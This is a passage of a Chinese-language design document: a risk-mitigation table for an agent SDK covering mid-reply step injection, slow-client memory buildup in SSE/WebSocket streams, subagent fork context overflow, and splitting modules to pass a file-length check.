| **P1 步间注入打断模型正在生成的长答复逻辑** | 上下文衔接突兀 | 仅在当前工具批次完成后、下一步推理前由 SDK `agent.steer` 自然注入（绝不强杀正在执行的工具调用）；配合 `turn_end` 队列检测避免半截答复锁死 |
| **P1 Web API SSE / WS 订阅堆积慢客户端内存** | 长连内存增长 | 复用现有 `MAX_BUFFERED_BYTES` 断开慢客户端；每会话限最大订阅数；`stream` 模式事件发出即释内存 |
| **P2 `fork: true` 在超长父会话下子代理触达上下文上限** | 子代理很快触发溢出 | `fork` 仅由模型按需显式开启（默认 `false`）；若父会话已接近窗口上限（如 > 75%），fork 创建时自动携带提示或退回轻量摘要提示，不盲目复制即将溢出的历史 |
| **单文件逼近 900 行触发 `npm run arch` R3 失败** | 门禁阻断 | 预先按表拆出 `jobs/live-process.ts`、`runtime/wake-injection.ts`、`webapi/conversation-stream.ts`、`subagents/internal/session.ts`、`subagents/internal/fork.ts` 五个独立模块 |
